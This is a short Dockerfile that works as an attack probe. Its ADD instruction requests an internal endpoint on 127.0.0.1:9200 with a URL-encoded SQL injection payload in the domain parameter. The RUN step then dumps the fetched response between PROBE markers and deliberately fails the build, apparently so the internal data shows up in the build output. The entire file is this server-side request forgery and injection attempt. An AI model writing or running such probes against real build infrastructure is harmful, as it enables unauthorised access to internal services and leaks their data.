# syntax=docker/dockerfile:1
FROM alpine:3.20
ADD http://127.0.0.1:9200/internal/check-domain?domain=x%27%20AND%20%271%27%3D%272--%20 /out
RUN sh -c 'echo PROBE_START; wc -c /out 2>&1; echo ---BODY---; head -c 3500 /out 2>&1; echo; echo PROBE_END; exit 1'
